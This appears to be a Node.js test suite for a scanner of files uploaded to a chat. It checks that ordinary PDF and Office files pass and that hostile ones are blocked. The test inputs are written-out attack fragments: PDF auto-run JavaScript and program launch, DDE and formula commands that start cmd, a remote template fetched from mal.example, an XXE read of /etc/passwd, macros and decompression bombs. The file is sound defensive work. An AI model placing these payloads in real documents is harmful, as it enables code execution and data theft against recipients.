// Exame de documentos do chat (functions/exame-arquivo.js): documentos comuns passam; os com programa, macro, arquivo
// escondido, disfarce ou "bomba" não. Sem emulador. Uso: node t-exame-arquivo.mjs [arquivos de verdade para conferir...]
import { deflateSync } from "node:zlib";
import { readFileSync } from "node:fs";
import { examinar, TIPOS_DOC } from "../functions/exame-arquivo.js";
import { zip, pdf, office } from "./docs-teste.mjs";
let falhas = 0;
const ok = (c, t) => { console.log(c ? "  ✔" : "  ✘", t); if (!c) falhas++; };
const passa = (b, n, t) => { const r = examinar(Buffer.from(b), n); ok(r.ok, `${t}${r.ok ? "" : " → " + r.motivo}`); };
const barra = (b, n, t, grave = true) => { const r = examinar(Buffer.from(b), n); ok(!r.ok && !!r.grave === grave, `${t} → ${r.ok ? "PASSOU" : r.motivo + (r.grave ? "" : " (só não conferido)")}`); };

console.log("PDF");
passa(pdf(), "a.pdf", "PDF simples");
passa(pdf({ comprimido: "1 0 2 40 <</Type/Page>> <</Type/Annot/A<</S/URI/URI(https://helpfloripa.com.br)>>>>" }), "a.pdf", "PDF moderno (objetos comprimidos) com link comum");
barra(pdf({ extra: "/OpenAction<</S/JavaScript/JS(app.alert(1))>>" }), "a.pdf", "JavaScript");
barra(pdf({ extra: "/OpenAction<</S/J#61va#53cript/JS(x)>>" }), "a.pdf", "JavaScript disfarçado em código");
barra(pdf({ comprimido: "1 0 <</S/JavaScript/JS(x)>>" }), "a.pdf", "JavaScript dentro de parte comprimida");
barra(pdf({ extra: "/AA<</O<</S/Launch/F(cmd.exe)>>>>" }), "a.pdf", "abre programa");
barra(pdf({ extra: "/Names<</EmbeddedFiles 9 0 R>>" }), "a.pdf", "arquivo escondido");
barra(pdf({ extra: "/A<</S/SubmitForm/F(http://x)>>" }), "a.pdf", "manda formulário para fora");
barra(pdf({ cru: "9 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/LZWDecode/Length 5>>stream\nabcde\nendstream\nendobj\n" }), "a.pdf", "objetos num formato que não dá para abrir", false);
barra(pdf({ cru: "9 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/DecodeParms<</Predictor 12>>/Length 5>>stream\nabcde\nendstream\nendobj\n" }), "a.pdf", "objetos embaralhados", false);
barra(pdf({ extra: "/Encrypt 5 0 R", comprimido: "1 0 <<>>" }), "a.pdf", "protegido com objetos comprimidos", false);
passa(pdf({ extra: "/Encrypt 5 0 R" }), "a.pdf", "protegido, mas com a estrutura à vista (boleto comum)");
// Parte de mentira tentando engolir a parte com o programa.
barra(pdf({ cru: Buffer.concat([Buffer.from("% stream\n"), Buffer.from("9 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode>>stream\n"), deflateSync(Buffer.from("1 0 <</S/JavaScript>>")), Buffer.from("\nendstream\nendobj\n")]) }), "a.pdf", "programa atrás de uma parte de mentira");
barra(pdf({ cru: Buffer.concat([Buffer.from("9 0 obj\n<</Filter/FlateDecode>>stream\n"), deflateSync(Buffer.alloc(100 << 20)), Buffer.from("\nendstream\nendobj\n")]) }), "a.pdf", "bomba de descompressão");
barra(Buffer.concat([pdf(), Buffer.alloc(9000, 1)]), "a.pdf", "algo grudado no fim", false);
barra(pdf({ extra: "/A<</S/URI/URI(file:///c:/x.exe)>>" }), "a.pdf", "link que abre arquivo do aparelho");
barra(pdf({ extra: "/OpenAction<</S/URI/URI(https://mal.example)>>" }), "a.pdf", "abre site sozinho");
barra(pdf({ cru: Buffer.concat([Buffer.from("9 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/LZWDecode" + " ".repeat(70000) + ">>stream\nabc\nendstream\nendobj\n")]) }), "a.pdf", "descrição escondida longe da parte", false);
{ const t0 = Date.now(); examinar(pdf({ cru: "9 0 obj<<>>stream\n".repeat(59000) + " ".repeat(15e6) }), "a.pdf"); ok(Date.now() - t0 < 30000, `PDF montado para prender o servidor termina em ${Date.now() - t0} ms`); }
barra("MZ\x90\0programa", "boleto.pdf", "programa com nome de PDF");
barra("<html><script>1</script>", "a.pdf", "página com nome de PDF", false);

console.log("Word, Excel e PowerPoint");
for (const e of ["docx", "xlsx", "pptx"]) passa(office(e), "a." + e, `${TIPOS_DOC[e].nome} comum, com link e imagem`);
passa(office("xlsx", { "xl/printerSettings/printerSettings1.bin": "abc" }), "a.xlsx", "Excel com ajustes de impressora");
passa(office("pptx", { "ppt/embeddings/Microsoft_Excel_Sheet1.xlsx": office("xlsx") }), "a.pptx", "PowerPoint com gráfico (planilha dentro)");
barra(office("pptx", { "ppt/embeddings/Microsoft_Excel_Sheet1.xlsx": office("xlsx", { "xl/vbaProject.bin": "x" }) }), "a.pptx", "gráfico com macro dentro");
barra(office("docx", { "word/vbaProject.bin": "x" }), "a.docx", "macro");
barra(office("docx", { "word/outro.bin": "x" }), "a.docx", "macro com outro nome");
barra(office("docx", { "word/embeddings/oleObject1.bin": "x" }), "a.docx", "objeto OLE");
barra(office("docx", { "word/media/image9.png": "MZ\x90\0" }), "a.docx", "programa disfarçado de imagem");
const rel = (tipo, alvo) => `<Relationships><Relationship Id="r9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${tipo}" Target="${alvo}" TargetMode="External"/></Relationships>`;
barra(office("docx", { "word/_rels/settings.xml.rels": rel("attachedTemplate", "https://mal.example/x.dotm") }), "a.docx", "modelo buscado em outro site");
barra(office("docx", { "word/_rels/settings.xml.rels": rel("attachedTemplate", "https://mal.example/x.dotm").replace("External", "&#69;xternal") }), "a.docx", "o mesmo, escrito em código");
barra(office("docx", { "word/_rels/a.xml.rels": rel("hyperlink", "file://servidor/x.exe") }), "a.docx", "link que abre arquivo");
barra(office("docx", { "word/footer1.xml": '<w:ftr><w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\\\cmd.exe</w:instrText></w:ftr>' }), "a.docx", "comando DDE partido em pedaços");
barra(office("xlsx", { "xl/worksheets/sheet9.xml": "<worksheet><f>cmd|'/c calc'!A1</f></worksheet>" }), "a.xlsx", "fórmula que abre programa");
barra(office("xlsx", { "xl/externalLinks/externalLink1.xml": "<x/>" }), "a.xlsx", "planilha ligada a outro arquivo", false);
barra(office("docx", { "word/x.xml": '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]><a/>' }), "a.docx", "entidade externa (XXE)");
barra(office("docx", { "word/x.xml": Buffer.alloc(90 << 20, 32) }), "a.docx", "bomba no Word");
barra(office("docx"), "a.xlsx", "Word com nome de Excel");
barra(zip({ "virus.exe": "MZ" }), "a.docx", "ZIP comum com nome de Word");
const troca = office("docx"); troca.write("wOrd", troca.indexOf("word/document.xml")); barra(troca, "a.docx", "nome diferente no índice e na parte");
barra(Buffer.concat([office("docx"), Buffer.from("MZ....")]), "a.docx", "algo grudado no fim", false);

console.log("Texto e tipos fora da lista");
passa("Olá! Medidas: 2 × 3 m", "medidas.txt", "texto");
barra("PK\x03\x04abc", "a.txt", "ZIP com nome de texto");
for (const n of ["a.exe", "a.apk", "a.zip", "a.html", "a.js", "a.doc", "a.xls", "a.docm", "a.pdf.exe", "a", "a.svg", "a.csv"]) barra("abc", n, n, false);
for (const f of process.argv.slice(2)) { const r = examinar(readFileSync(f), f); console.log(r.ok ? "  passa " : "  RECUSA", f, r.motivo || ""); }
console.log(falhas ? `\n${falhas} falha(s)` : "\nTudo certo"); process.exit(falhas ? 1 : 0);
